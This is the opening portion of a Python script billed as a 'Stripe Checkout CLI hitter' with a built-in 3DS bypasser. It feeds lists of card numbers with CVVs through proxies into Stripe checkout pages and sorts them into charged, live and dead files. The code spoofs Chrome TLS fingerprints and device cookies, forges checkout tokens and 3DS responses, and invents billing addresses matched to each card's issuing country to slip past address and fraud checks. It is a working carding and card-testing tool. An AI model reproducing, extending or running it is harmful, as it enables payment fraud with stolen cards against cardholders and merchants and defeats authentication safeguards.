#!/usr/bin/env python3
"""
Stripe Checkout CLI hitter — 3DS bypasser built in.

CLI front-end for the /co tool's engine (stripe_co.py, inlined below). It mirrors
the bot's /co flow exactly, minus the Telegram/credits/plan plumbing:

    grab_session  ->  per card:
        charge  ->  rotate init_checksum  ->
        "Session Voided"  =>  re-grab + retry once  ->
        status==3ds  =>  bypass_3ds_co(...)          <- the bypasser
        hCaptcha      =>  poll_pi_status for the captcha window (or print solve URL)

The engine is copied verbatim from stripe_co.py, so co.py has no local
imports — it is fully self-contained (stdlib + requests only).

Run from the repo root and answer the prompts:

    python co.py            # charcoal/white console UI
    python co.py -d         # + step-by-step trace (3ds_debug.log)

It asks only for the checkout URL, cards (file / comma list / paste), and
optional proxy(s); every run option (workers, captcha wait, BIN lookup,
output dir) is picked automatically, then it runs the same flow as the
bot's /co.

Cards are cc|mm|yy|cvv or cc:mm:yy:cvv (spaces/dashes in the number are fine).
Proxies are host:port, user:pass:host:port, or a full URL (http://, socks5://).

Billing identity (address, city, postal format, phone, e-mail domain, language,
timezone, cardholder name) is derived from the card's BIN country, so a non-US
card never gets a US billing block.

Transport impersonates Chrome through curl_cffi when it is installed (real
JA3/JA4 + HTTP/2 fingerprint, per-card __stripe_* cookie triple, matching UA and
sec-ch-ua headers); without curl_cffi it falls back to a Chrome-shaped urllib3
TLS adapter. `pip install curl_cffi` is recommended.

Result files land in the output dir (default results/):
    charged.txt  live.txt  dead.txt  errors.txt  captcha.txt

Debugging: `python co.py -d` traces every step (session init, PM, confirm, 3DS
method frame, authenticate, every ACS hop, validate, forged CRes, hook post,
challenge_complete, PI polls) as faint console lines and appends them to
`3ds_debug.log` (override with STRIPE_DEBUG_LOG; STRIPE_DEBUG=1 works too).
Step names are stable and grep-friendly (`walk.hop`, `acs_validate.answer`,
`finish.forged`, `pi.final`); long blobs are elided at 160 chars.
"""

from __future__ import annotations

import base64
import concurrent.futures as cf
import hashlib
import html
import json
import logging
import os
import random
import re
import ssl
import sys
import threading
import time
import types
import uuid
from dataclasses import dataclass, field
from datetime import datetime
from zoneinfo import ZoneInfo
from urllib.parse import quote, unquote

import requests
from requests.adapters import HTTPAdapter
from urllib3.util.ssl_ import create_urllib3_context


# Force UTF-8 on the streams so unicode survives any console code page; the
# human-facing output below stays ASCII anyway for maximum terminal/log safety.
for _stream in (sys.stdout, sys.stderr):
    try:
        _stream.reconfigure(encoding="utf-8")
    except Exception:
        pass

try:
    import urllib3
    urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
except Exception:
    pass

# ── Theme ────────────────────────────────────────────────────────────────────
#
# Charcoal + white: one dark base, one bright ink, four muted accents and a
# hairline rule. Every accent is desaturated so nothing shouts on charcoal.
# rich is optional - without it the same layout prints as plain text.

try:
    from rich.console import Console
    from rich.table import Table
    from rich import box as _rbox
    from rich.markup import escape as _escape
    from rich.padding import Padding
    from rich.theme import Theme

    _THEME = Theme({
        "ui.brand": "bold #EDEFF3",
        "ui.accent": "#AEB6C2",
        "ui.value": "#D7DCE4",
        "ui.muted": "#7C8590",
        "ui.faint": "#4F565E",
        "ui.rule": "#272B32",
        "ui.head": "#69717B",
        "ui.ok": "#8FD3A6",
        "ui.warn": "#E0BE6B",
        "ui.bad": "#E08B8B",
        "ui.info": "#8FB4DA",
    })
    console = Console(theme=_THEME, style="on #15171B", highlight=False)
    HAVE_RICH = True
except Exception:  # rich is optional — fall back to plain prints
    console = None
    HAVE_RICH = False

    def _escape(s: str) -> str:
        return s


# Glyphs: refined when rich is present, plain ASCII otherwise so the output
# still renders in a legacy cp1252 console.
_DOT = "·" if HAVE_RICH else "."
_DASH = "─" if HAVE_RICH else "-"
_ARROW = "→" if HAVE_RICH else "->"
_ELLIP = "…" if HAVE_RICH else "..."
_BULLET = "●" if HAVE_RICH else "*"
_RING = "○" if HAVE_RICH else "o"
_MASK = "•" if HAVE_RICH else "*"

# ── Inlined engine (forked from stripe_co.py, hardened here) ────────────────

logger = logging.getLogger(__name__)

_DEBUG = os.environ.get("STRIPE_DEBUG", "") == "1" or \
    os.environ.get("STRIPE_LOG_LEVEL", "").upper() == "DEBUG"
_DEBUG_LOG = os.environ.get("STRIPE_DEBUG_LOG", "3ds_debug.log")
_DUMP = os.environ.get("STRIPE_DUMP", "") == "1"
_DUMP_DIR = os.environ.get("STRIPE_DUMP_DIR", "3ds_dump")
_DUMP_N = [0]
_EGRESS_CACHE: dict = {}
_EGRESS_LOCK = threading.Lock()
_DBG_LOCK = threading.Lock()

# checkout.js build salt seen in the live bundles on 2026-11-08 (module 8546
# STRIPE_JS_BUILD_SALT) — feeds payment_user_agent and the rv_timestamp salts.
# These must match the live checkout.js bundle; env-overridable so a Stripe
# build bump doesn't require editing code.
_JS_BUILD = os.environ.get("STRIPE_JS_BUILD", "f15915056d")

# rv_timestamp: required confirm param. Server-verifiable caesar(+11) of
# encodeURIComponent(btoa(xor5(JSON))) with hard-coded build salts — the
# SPA's exact construction (modules 9079 + 3950 + the caesar helper).
_RV_TS = "2024-01-01 00:00:00 -0000"
_RV_SALT = os.environ.get("STRIPE_RV_SALT", "f15915056db6a7a35fe5d5a2c6d1c28093b0f943")
_SV_SALT = os.environ.get("STRIPE_SV_SALT", "11981fc8cdc15e721520faef1b54f231f8e198fbfdb04526d8c73f1ca9b6caf4")

# Stripe-Version the checkout SPA pins on its 3DS control calls.
_STRIPE_VERSION = os.environ.get("STRIPE_API_VERSION", "2022-08-01")

# ── TLS / HTTP Fingerprint ───────────────────────────────────────────────────
#
# Primary transport is curl_cffi: it replays the real Chrome JA3/JA4, ALPN and
# HTTP/2 settings (header order included), which a requests/urllib3 stack cannot
# fake. The urllib3 adapter below is only the fallback for when curl_cffi is
# missing — it at least pins a Chrome-shaped cipher list.

try:
    from curl_cffi import requests as cffi_requests
    HAVE_CURL_CFFI = True
except Exception:  # pragma: no cover - optional dependency
    cffi_requests = None
    HAVE_CURL_CFFI = False

# curl_cffi's "chrome" alias resolves to its newest Chrome profile; the UA below
# must stay in lockstep with it so UA and TLS/HTTP2 fingerprint agree.
_CFFI_IMPERSONATE = "chrome"
_CHROME_MAJOR = "146"
_CHROME_FULL = "146.0.0.0"

# TLS verification is off by default (current behavior): Stripe endpoints are
# hit through arbitrary user proxies with MITM-prone interception chains that
# fail standard CA pinning. Set STRIPE_VERIFY_TLS=1 to re-enable.
VERIFY_TLS = os.environ.get("STRIPE_VERIFY_TLS", "0") == "1"

_CHROME_CIPHERS = (
    "TLS_AES_128_GCM_SHA256:TLS_AES_256_GCM_SHA384:TLS_CHACHA20_POLY1305_SHA256:"
    "ECDHE-ECDSA-AES128-GCM-SHA256:ECDHE-RSA-AES128-GCM-SHA256:"
    "ECDHE-ECDSA-AES256-GCM-SHA384:ECDHE-RSA-AES256-GCM-SHA384:"
    "ECDHE-ECDSA-CHACHA20-POLY1305:ECDHE-RSA-CHACHA20-POLY1305"
)


class _TLSAdapter(HTTPAdapter):
    def _make_ctx(self):
        ctx = create_urllib3_context(ssl_version=ssl.PROTOCOL_TLS_CLIENT)
        ctx.minimum_version = ssl.TLSVersion.TLSv1_2
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        ctx.set_ciphers(_CHROME_CIPHERS)
        try:
            ctx.set_ecdh_curve("X25519:P-256:P-384")
        except Exception:
            pass
        try:
            ctx.set_alpn_protocols(["h2", "http/1.1"])
        except Exception:
            pass
        return ctx

    def init_poolmanager(self, *args, **kwargs):
        kwargs["ssl_context"] = self._make_ctx()
        return super().init_poolmanager(*args, **kwargs)

    def proxy_manager_for(self, proxy, **proxy_kwargs):
        proxy_kwargs["ssl_context"] = self._make_ctx()
        return super().proxy_manager_for(proxy, **proxy_kwargs)


# ── Helpers ──────────────────────────────────────────────────────────────────

_UA_WINDOWS = (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) "
    f"Chrome/{_CHROME_FULL} Safari/537.36"
)
_UA_MACOS = (
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) "
    f"Chrome/{_CHROME_FULL} Safari/537.36"
)
_UA_LINUX = (
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) "
    f"Chrome/{_CHROME_FULL} Safari/537.36"
)

# brand list Chrome 146 actually emits (order and grease token included)
_SEC_CH_UA = (
    f'"Chromium";v="{_CHROME_MAJOR}", "Google Chrome";v="{_CHROME_MAJOR}", '
    '"Not_A Brand";v="99"'
)

_DEVICE_PROFILES = [
    # ua, platform, mobile, sec-ch-ua-platform, screen (w,h), dpr, cores, mem
    (_UA_WINDOWS, "Win32", False, '"Windows"', (1536, 864), 1.25, 8, 8),
    (_UA_WINDOWS, "Win32", False, '"Windows"', (1920, 1080), 1.0, 12, 8),
    (_UA_WINDOWS, "Win32", False, '"Windows"', (1366, 768), 1.0, 4, 8),
    (_UA_WINDOWS, "Win32", False, '"Windows"', (2560, 1440), 1.0, 16, 16),
    (_UA_WINDOWS, "Win32", False, '"Windows"', (1600, 900), 1.25, 8, 8),
    (_UA_MACOS, "MacIntel", False, '"macOS"', (1728, 1117), 2.0, 10, 16),
    (_UA_MACOS, "MacIntel", False, '"macOS"', (1512, 982), 2.0, 8, 8),
    (_UA_LINUX, "Linux x86_64", False, '"Linux"', (1920, 1080), 1.0, 8, 8),
]

# Colors / misc that never change per device
_COLOR_DEPTH = "24"


def _ua():
    return random.choice(_DEVICE_PROFILES)[0]


def _uuidv4():
    return str(uuid.uuid4())


def proxy_device_id(proxy, salt):
    seed = proxy or "direct"
    # Coarse weekly bucket: stable within a week per proxy, rotates across weeks.
    week = int(time.time()) // 604800
    h = hashlib.md5((seed + salt + str(week)).encode()).hexdigest()
    base = "{}-{}-4{}-{}{}-{}".format(
        h[0:8], h[8:12], h[13:16],
        format((int(h[16], 16) & 0x3) | 0x8, "x"), h[17:20],
        h[20:32],
    )
    # Live __stripe_* cookies are 42 chars: uuid4 + 6-hex suffix. Keep the shape
    # even without a proxy — a 36-char value is a tell.
    suffix = hashlib.md5((seed + salt + "2").encode()).hexdigest()[:6]
    return base + suffix


def xor_encode(text):
    return "".join(chr(ord(c) ^ 5) for c in text)


def _spa_b64_encode(text):
    """Module 3950: space-pad to a 3-byte multiple, xor5, btoa, encodeURIComponent."""
    pad = (3 - len(text) % 3) % 3
    padded = text + " " * pad
    b64 = base64.b64encode(xor_encode(padded).encode("latin-1")).decode()
    # encodeURIComponent keeps A-Za-z0-9 -_.!~*'()
    return quote(b64, safe="!~*'()")


def _caesar(text, n=11):
    return "".join(chr((ord(c) - 32 + n) % 95 + 32) for c in text)


def rv_timestamp():
    """The SPA's exact rv_timestamp construction (required confirm field)."""
    payload = json.dumps(
        {"rvTs": _RV_TS, "rv": _RV_SALT, "sv": _SV_SALT},
        separators=(",", ":"),
    )
    return _caesar(_spa_b64_encode(payload), 11)


def frontend_execution(outcome, started_ms=None, completed_ms=None, timeout=None):
    """btoa(JSON) serializer the SPA sends as frontend_execution on 3ds2/authenticate.

    Real wire key order is fingerprintOutcome, fingerprintCompletedAt,
    fingerprintTimeout, fingerprintStartedAt (json.dumps preserves dict order).
    timeout is the fingerprintingMaxTimeout int (seconds) — sent only when given.
    """
    obj = {"fingerprintOutcome": outcome}
    if completed_ms is not None:
        obj["fingerprintCompletedAt"] = completed_ms
    if timeout is not None:
        obj["fingerprintTimeout"] = timeout
    if started_ms is not None:
        obj["fingerprintStartedAt"] = started_ms
    return base64.b64encode(json.dumps(obj, separators=(",", ":")).encode()).decode()


# Defaults the live SPA applies before reading the optimization payload (module
# 2546 of controller-with-preconnect: `a = {skipFingerprint:!1, ...}`).
_3DS_OPT_DEFAULTS = {
    "method_timeout": 10,
    "skip_method": False,
    "sandbox_method": False,
    "sandbox_challenge": False,
    "fullscreen_hosted_challenge": False,
    "fullscreen_challenge": False,
    "show_loading_bar": False,
    "show_challenge_frame_during_fingerprinting": False,
    "warn_on_abandon": False,
    "full_passkey_attributes": False,
}


def _frontend_optimizations(sdk):
    """Decode three_ds_frontend_optimizations into the SPA's normalized shape.

    The wire value is base64 JSON with SNAKE_CASE keys (method_timeout,
    skip_method, fullscreen_hosted_challenge, ...) — the camelCase names are the
    SPA's internal fields, not the payload keys. Unknown/missing entries fall
    back to the same defaults the bundle hard-codes.
    """
    out = dict(_3DS_OPT_DEFAULTS)
    raw = sdk.get("three_ds_frontend_optimizations") if isinstance(sdk, dict) else None
    if not raw:
        return out
    try:
        pad = raw + "=" * (-len(raw) % 4)
        decoded = json.loads(base64.b64decode(pad).decode())
    except Exception:
        return out
    if not isinstance(decoded, dict):
        return out
    for key, default in _3DS_OPT_DEFAULTS.items():
        val = decoded.get(key)
        if isinstance(val, bool):
            out[key] = val
        elif isinstance(val, int) and not isinstance(val, bool):
            out[key] = val
        elif val is None:
            out[key] = default
    return out


# use_stripe_sdk keys the current build is known to produce — anything outside
# this set is logged so a Stripe-side schema change shows up instead of being
# silently dropped.
_SDK_KNOWN_KEYS = {
    "type",
    "three_d_secure_2_source",
    "server_transaction_id",
    "three_ds_method_url",
    "three_ds_frontend_optimizations",
    "merchant",
    "gateway",
    "stripe_js",
    "source_redirect",
    "redirect_url",
    "published",
    # seen live 2026-11-08 (NOVASCENT checkout): informational echoes the SPA
    # consumes for SPC/one-click and 2.2.0 DS routing — no client action needed.
    "one_click_authn",
    "directory_server_name",
    "directory_server_encryption",
    # 3DS2 authenticate echoes the custom auth block / DS access token the ITMX
    # gateway needs, and the raw optimizations origin fields.
    "access_token",
    "three_d_secure_2_intent",
    "publishable_key",
}


def _build_3ds_data(sdk, source, server_tid, pk, pi_id, secret, ua_str, fp, proxy):
    """Shared 3ds_data payload for both charge() 3DS returns (hCaptcha + main)."""
    if not isinstance(sdk, dict):
        sdk = {}
    unknown = set(sdk) - _SDK_KNOWN_KEYS
    if unknown:
        logger.info("unrecognized use_stripe_sdk keys: %s", sorted(unknown))
    opt = _frontend_optimizations(sdk)
    # method_timeout is the SPA's fingerprint window in seconds; the frame
    # clamps anything outside 1-10 back to 10.
    try:
        max_timeout = int(opt.get("method_timeout") or 10)
    except (TypeError, ValueError):
        max_timeout = 10
    max_timeout = max(1, min(10, max_timeout))
    return {
        "source": source,
        "server_tid": server_tid,
        "pk": pk,
        "pi_id": pi_id,
        "secret": secret,
        "ua_str": ua_str,
        "browser_lang": fp.lang,
        "browser_tz": fp.tz,
        "browser_zone": fp.zone,
        "platform": fp.platform,
        "method_url": sdk.get("three_ds_method_url", ""),
        "skip_fingerprint": bool(opt.get("skip_method")),
        "merchant": sdk.get("merchant", ""),
        "max_timeout": max_timeout,
        "fullscreen_override": bool(opt.get("fullscreen_hosted_challenge") or opt.get("fullscreen_challenge")),
        "ch_platform": fp.ch_platform,
        "mobile": fp.mobile,
        "accept_language": fp.accept_language,
        "screen_w": fp.screen_w,
        "screen_h": fp.screen_h,
        "color_depth": _COLOR_DEPTH,
        "cookies": _stripe_cookie(fp),
        "proxy": proxy,
    }


def parse_card(s):
    parts = re.split(r"[|:]", s.strip())
    # accept 4 OR MORE fields — some sources append extra data after the cvv;
    # only fewer than 4 is unparseable
    if len(parts) < 4:
        return None
    parts = parts[:4]
    cc = parts[0].strip()
    mm = parts[1].strip().zfill(2)
    yy = parts[2].strip()
    if len(yy) <= 2:
        yy = "20" + yy
    cvv = parts[3].strip()
    return {"cc": cc, "mm": mm, "yy": yy, "cvv": cvv}


# ── BIN Lookup ───────────────────────────────────────────────────────────────

# Third-party BIN services — they receive the 6-digit BIN (never the full PAN).
BIN_API_1 = os.environ.get("STRIPE_BIN_API_1", "https://bins.antipublic.cc/bins/{bin6}")
BIN_API_2 = os.environ.get("STRIPE_BIN_API_2", "https://data.handyapi.com/bin/{bin6}")

def _extract_bin_country_code(d):
    for k in ("country_code", "countryCode", "CountryCode", "iso_code2", "ISO", "iso"):
        val = d.get(k)
        if not val or not isinstance(val, str):
            continue
        c = re.sub(r"[^A-Za-z]", "", val).upper()
        if len(c) == 2:
            return c
    country = d.get("country")
    if isinstance(country, str) and len(country) == 2:
        c = country.upper()
        if re.match(r"^[A-Z]{2}$", c):
            return c
    nested = d.get("Country")
    if isinstance(nested, dict):
        a2 = nested.get("A2")
        if isinstance(a2, str):
            c = re.sub(r"[^A-Za-z]", "", a2).upper()
            if len(c) == 2:
                return c
    return ""


def _issuer_country_override(bank, country_name, api_code):
    api_code = re.sub(r"[^A-Za-z]", "", str(api_code)).upper()
    api_code = api_code if len(api_code) == 2 else ""
    blob = (str(bank) + " " + str(country_name)).lower()
    if re.search(r"\bwielkopolsk|\bpolsk[iy]?\s+bank|\bs\.\s*p\.\s*z\s*o\.?\s*o\.?\b|pko\s*bp|bank\s*pekao|millennium|santander\s*bank\s*polska|ing\s*\(?pol|getin\s*noble", blob, re.I):
        return "PL"
    if re.search(r"\bhdfc\b|\bicici\b|\baxis\b|\bstate\s+bank\b|\bsbi\b|\bbank\s*of\s*india\b|\bpunjab\s+national\b", blob, re.I):
        return "IN"
    return api_code


def bin_lookup(bin6, proxy=None):
    # BIN lookups intentionally go through the same egress (proxy) as the card
    # flow, so the issuer/geo data matches the IP Stripe sees on the charge.
    def _get(url):
        try:
            s = _build_session(proxy)
        except Exception:
            return {}
        d = {}
        # one retry (2 attempts total) per endpoint on exception/empty body
        for _ in range(2):
            try:
                r = s.get(url, timeout=10)
                d = r.json() if r.status_code == 200 else {}
            except Exception:
                d = {}
            if d:
                break
        return d

    d = _get(BIN_API_1.format(bin6=bin6))

    if d.get("brand"):
        ccode = _extract_bin_country_code(d)
        ccode = _issuer_country_override(d.get("bank", ""), d.get("country_name", ""), ccode)
        return {
            "brand": d.get("brand", "UNKNOWN").upper(),
            "type": d.get("type", "UNKNOWN").upper(),
            "level": d.get("level", "STANDARD").upper(),
            "bank": d.get("bank", "Unknown"),
            "country": d.get("country_name", "Unknown"),
            "country_code": ccode,
        }

    d = _get(BIN_API_2.format(bin6=bin6))

    ccode = _extract_bin_country_code(d)
    nested = d.get("Country", {})
    if not ccode and isinstance(nested, dict):
        a2 = nested.get("A2", "")
        ccode = re.sub(r"[^A-Za-z]", "", str(a2)).upper()[:2]
    ccode = _issuer_country_override(d.get("Issuer", ""), nested.get("Name", "") if isinstance(nested, dict) else "", ccode)

    return {
        "brand": d.get("Scheme", "UNKNOWN").upper(),
        "type": d.get("Type", "UNKNOWN").upper(),
        "level": d.get("CardTier", "STANDARD").upper(),
        "bank": d.get("Issuer", "Unknown"),
        "country": nested.get("Name", "Unknown") if isinstance(nested, dict) else "Unknown",
        "country_code": ccode if len(ccode) == 2 else "",
    }


# ── Billing / Identity Generation ────────────────────────────────────────────

# Curated street-level addresses for the big card-issuing markets. Every other
# country gets a street synthesised from a language-appropriate pool and a real
# city/postal pair from _BILLING_CITIES, so billing never falls back to a US
# address for a non-US card (the old fallback cost AVS and tax checks).
_BILLING_ADDRESSES = {
    "US": [
        ("3501 S Main St", "Gainesville", "FL", "32601"),
        ("3501 Main St", "Frederica", "DE", "19946"),
        ("311 Otter Way", "Frederica", "DE", "19946"),
        ("5035 93rd Ave", "Pinellas Park", "FL", "33782"),
        ("635 Orange Ct", "Rockledge", "FL", "32955"),
        ("190 SW 3rd Ct", "Florida City", "FL", "33034"),
        ("1420 N Highland Ave", "Los Angeles", "CA", "90028"),
        ("88 E Wacker Pl", "Chicago", "IL", "60601"),
        ("701 5th Ave", "Seattle", "WA", "98104"),
        ("45 Rockefeller Plz", "New York", "NY", "10111"),
        ("1201 Main St", "Dallas", "TX", "75202"),
    ],
    "GB": [
        ("221B Baker Street", "London", "", "NW1 6XE"),
        ("10 Downing Street", "London", "", "SW1A 2AA"),
        ("1 Princes Street", "Edinburgh", "", "EH2 2EQ"),
        ("30 St Mary Axe", "London", "", "EC3A 8BF"),
        ("48 Deansgate", "Manchester", "", "M3 2FF"),
        ("12 Colmore Row", "Birmingham", "", "B3 2QD"),
    ],
    "CA": [
        ("100 Queen St W", "Toronto", "ON", "M5H 2N2"),
        ("123 Main St", "Vancouver", "BC", "V6B 1A1"),
        ("745 Rue de la Gauchetiere O", "Montreal", "QC", "H5A 1E3"),
        ("88 Wellington St", "Ottawa", "ON", "K1A 0A9"),
        ("220 8 Ave SW", "Calgary", "AB", "T2P 1B5"),
    ],
    "DE": [
        ("Marienplatz 8", "Munich", "BY", "80331"),
        ("Unter den Linden 77", "Berlin", "BE", "10117"),
        ("Neuer Wall 72", "Hamburg", "HH", "20354"),
        ("Zeil 106", "Frankfurt am Main", "HE", "60313"),
        ("Hohe Strasse 68", "Cologne", "NW", "50667"),
    ],
    "FR": [
        ("52 Rue de Rivoli", "Paris", "IDF", "75004"),
        ("12 Cours Mirabeau", "Aix-en-Provence", "PAC", "13100"),
        ("40 La Canebiere", "Marseille", "PAC", "13001"),
        ("8 Place Bellecour", "Lyon", "ARA", "69002"),
        ("3 Rue Sainte-Catherine", "Bordeaux", "NAQ", "33000"),
    ],
    "AU": [
        ("1 Macquarie St", "Sydney", "NSW", "2000"),
        ("200 Collins St", "Melbourne", "VIC", "3000"),
        ("Queen St Mall", "Brisbane", "QLD", "4000"),
        ("77 St Georges Tce", "Perth", "WA", "6000"),
        ("25 Grenfell St", "Adelaide", "SA", "5000"),
    ],
    "JP": [
        ("1-1 Marunouchi", "Chiyoda", "TY", "100-0005"),
        ("2-8-1 Nishishinjuku", "Shinjuku", "TY", "163-8001"),
        ("3-2-1 Umeda", "Osaka", "OS", "530-0001"),
        ("1-1 Sannomaru", "Nagoya", "AI", "460-0001"),
    ],
    "IT": [
        ("Piazza del Colosseo 1", "Roma", "RM", "00184"),
        ("Via Monte Napoleone 8", "Milano", "MI", "20121"),
        ("Via Toledo 256", "Napoli", "NA", "80132"),
        ("Via Rizzoli 12", "Bologna", "BO", "40125"),
    ],
    "ES": [
        ("Calle de Alcala 42", "Madrid", "M", "28014"),
        ("Passeig de Gracia 43", "Barcelona", "B", "08007"),
        ("Calle Sierpes 24", "Sevilla", "SE", "41004"),
        ("Gran Via 32", "Bilbao", "BI", "48009"),
    ],
    "NL": [
        ("Damrak 1", "Amsterdam", "NH", "1012 LG"),
        ("Coolsingel 40", "Rotterdam", "ZH", "3011 AD"),
        ("Oudegracht 120", "Utrecht", "UT", "3511 AW"),
        ("Grote Markt 22", "Den Haag", "ZH", "2511 BJ"),
    ],
    "IE": [
        ("O'Connell Street Upper", "Dublin", "D", "D01 F5P8"),
        ("St Patrick's St", "Cork", "M", "T12 YX76"),
        ("Shop Street 15", "Galway", "G", "H91 D3C6"),
    ],
    "IN": [
        ("12 MG Road", "Bengaluru", "KA", "560001"),
        ("145 Nehru Place", "New Delhi", "DL", "110019"),
        ("Nariman Point", "Mumbai", "MH", "400021"),
        ("Salt Lake Sector V", "Kolkata", "WB", "700091"),
        ("8 Anna Salai", "Chennai", "TN", "600002"),
        ("Road No 12 Banjara Hills", "Hyderabad", "TG", "500034"),
    ],
    "PL": [
        ("ul. Marszalkowska 104/122", "Warszawa", "", "00-006"),
        ("ul. Piotrkowska 270", "Lodz", "", "90-361"),
        ("ul. Florianska 41", "Krakow", "", "31-019"),
        ("ul. Dluga 24", "Gdansk", "", "80-827"),
    ],
    "BE": [
        ("Rue Neuve 123", "Brussels", "", "1000"),
        ("Meir 50", "Antwerp", "", "2000"),
        ("Veldstraat 82", "Ghent", "", "9000"),
    ],
}

# City / region / postal triples per country. Used to build a country-correct
# address whenever the country has no curated street above.
_BILLING_CITIES = {
    "AT": [("Vienna", "W", "1010"), ("Graz", "ST", "8010")],
    "CH": [("Zurich", "ZH", "8001"), ("Geneva", "GE", "1201")],
    "LU": [("Luxembourg", "L", "1111"), ("Esch-sur-Alzette", "ES", "4001")],
    "PT": [("Lisbon", "11", "1100-148"), ("Porto", "13", "4000-322")],
    "GR": [("Athens", "A", "105 58"), ("Thessaloniki", "B", "546 22")],
    "CZ": [("Prague", "PR", "110 00"), ("Brno", "JM", "602 00")],
    "SK": [("Bratislava", "BL", "811 01"), ("Kosice", "KI", "040 01")],
    "HU": [("Budapest", "BU", "1051"), ("Debrecen", "HB", "4024")],
    "RO": [("Bucharest", "B", "010011"), ("Cluj-Napoca", "CJ", "400001")],
    "BG": [("Sofia", "22", "1000"), ("Plovdiv", "16", "4000")],
    "HR": [("Zagreb", "21", "10000"), ("Split", "17", "21000")],
    "SI": [("Ljubljana", "61", "1000"), ("Maribor", "71", "2000")],
    "RS": [("Belgrade", "00", "11000"), ("Novi Sad", "00", "21000")],
    "BA": [("Sarajevo", "BIH", "71000"), ("Banja Luka", "BIH", "78000")],
    "ME": [("Podgorica", "16", "81000"), ("Budva", "05", "85310")],
    "MK": [("Skopje", "85", "1000"), ("Bitola", "72", "7000")],
    "AL": [("Tirana", "TR", "1001"), ("Durres", "DR", "2001")],
    "EE": [("Tallinn", "37", "10111"), ("Tartu", "79", "50089")],
    "LV": [("Riga", "RIX", "1010"), ("Daugavpils", "DGV", "5401")],
    "LT": [("Vilnius", "VL", "01100"), ("Kaunas", "KU", "44280")],
    "UA": [("Kyiv", "30", "01001"), ("Lviv", "46", "79000")],
    "MD": [("Chisinau", "CU", "2001"), ("Balti", "BL", "3101")],
    "GE": [("Tbilisi", "TB", "0105"), ("Batumi", "AJ", "6000")],
    "AM": [("Yerevan", "ER", "0001"), ("Gyumri", "SH", "3101")],
    "AZ": [("Baku", "BA", "1000"), ("Ganja", "GA", "2000")],
    "KZ": [("Almaty", "ALA", "050000"), ("Astana", "AST", "010000")],
    "RU": [("Moscow", "MOW", "101000"), ("Saint Petersburg", "SPE", "190000")],
    "TR": [("Istanbul", "34", "34000"), ("Ankara", "06", "06000")],
    "IL": [("Tel Aviv", "TA", "6100000"), ("Haifa", "HA", "3100000")],
    "AE": [("Dubai", "DU", "00000"), ("Abu Dhabi", "AZ", "00000")],
    "SA": [("Riyadh", "01", "11564"), ("Jeddah", "02", "21431")],
    "QA": [("Doha", "DA", "00000"), ("Al Rayyan", "RA", "00000")],
    "KW": [("Kuwait City", "KU", "13001"), ("Hawalli", "HA", "32000")],
    "BH": [("Manama", "13", "317"), ("Riffa", "14", "902")],
    "OM": [("Muscat", "MA", "100"), ("Salalah", "ZU", "211")],
    "JO": [("Amman", "AM", "11118"), ("Zarqa", "AZ", "13110")],
    "LB": [("Beirut", "BA", "1107"), ("Tripoli", "AS", "1300")],
    "EG": [("Cairo", "C", "11511"), ("Alexandria", "ALX", "21500")],
    "MA": [("Casablanca", "CAS", "20000"), ("Rabat", "RAB", "10000")],
    "TN": [("Tunis", "11", "1000"), ("Sfax", "61", "3000")],
    "DZ": [("Algiers", "16", "16000"), ("Oran", "31", "31000")],
    "ZA": [("Johannesburg", "GP", "2001"), ("Cape Town", "WC", "8001")],
    "NG": [("Lagos", "LA", "100001"), ("Abuja", "FC", "900001")],
    "KE": [("Nairobi", "NA", "00100"), ("Mombasa", "MO", "80100")],
    "GH": [("Accra", "AA", "GA-001"), ("Kumasi", "AH", "AK-001")],
    "TZ": [("Dar es Salaam", "02", "11101"), ("Arusha", "01", "23101")],
    "UG": [("Kampala", "C", "00256"), ("Entebbe", "C", "00313")],
    "BR": [("Sao Paulo", "SP", "01310-100"), ("Rio de Janeiro", "RJ", "22021-001")],
    "MX": [("Mexico City", "CMX", "06000"), ("Guadalajara", "JAL", "44100")],
    "AR": [("Buenos Aires", "C", "C1002"), ("Cordoba", "X", "X5000")],
    "CL": [("Santiago", "RM", "8320000"), ("Valparaiso", "VS", "2340000")],
    "CO": [("Bogota", "DC", "110111"), ("Medellin", "ANT", "050001")],
    "PE": [("Lima", "LIM", "15001"), ("Arequipa", "ARE", "04001")],
    "UY": [("Montevideo", "MO", "11000"), ("Punta del Este", "MA", "20100")],
    "PY": [("Asuncion", "ASU", "1209"), ("Ciudad del Este", "APE", "7000")],
    "EC": [("Quito", "P", "170150"), ("Guayaquil", "G", "090150")],
    "CR": [("San Jose", "SJ", "10101"), ("Alajuela", "AL", "20101")],
    "PA": [("Panama City", "8", "0801"), ("Colon", "3", "0301")],
    "DO": [("Santo Domingo", "DN", "10201"), ("Santiago", "ST", "51000")],
    "GT": [("Guatemala City", "GU", "01001"), ("Quetzaltenango", "QZ", "09001")],
    "SG": [("Singapore", "SG", "018956"), ("Singapore", "SG", "238823")],
    "MY": [("Kuala Lumpur", "KUL", "50450"), ("Penang", "PNG", "10200")],
    "TH": [("Bangkok", "10", "10110"), ("Chiang Mai", "50", "50200")],
    "VN": [("Ho Chi Minh City", "SG", "700000"), ("Hanoi", "HN", "100000")],
    "ID": [("Jakarta", "JK", "10110"), ("Surabaya", "JI", "60111")],
    "PH": [("Makati", "MM", "1200"), ("Cebu City", "CE", "6000")],
    "HK": [("Hong Kong", "HK", "999077"), ("Kowloon", "KL", "999077")],
    "TW": [("Taipei", "TPE", "100"), ("Kaohsiung", "KHH", "800")],
    "KR": [("Seoul", "11", "04524"), ("Busan", "26", "48058")],
    "CN": [("Shanghai", "SH", "200000"), ("Beijing", "BJ", "100000")],
    "PK": [("Karachi", "SD", "74200"), ("Lahore", "PB", "54000")],
    "BD": [("Dhaka", "13", "1000"), ("Chattogram", "10", "4000")],
    "LK": [("Colombo", "1", "00100"), ("Kandy", "2", "20000")],
    "NP": [("Kathmandu", "BA", "44600"), ("Pokhara", "GA", "33700")],
    "NZ": [("Auckland", "AUK", "1010"), ("Wellington", "WGN", "6011")],
    "SE": [("Stockholm", "AB", "111 20"), ("Gothenburg", "O", "411 03")],
    "NO": [("Oslo", "03", "0150"), ("Bergen", "46", "5003")],
    "DK": [("Copenhagen", "84", "1050"), ("Aarhus", "82", "8000")],
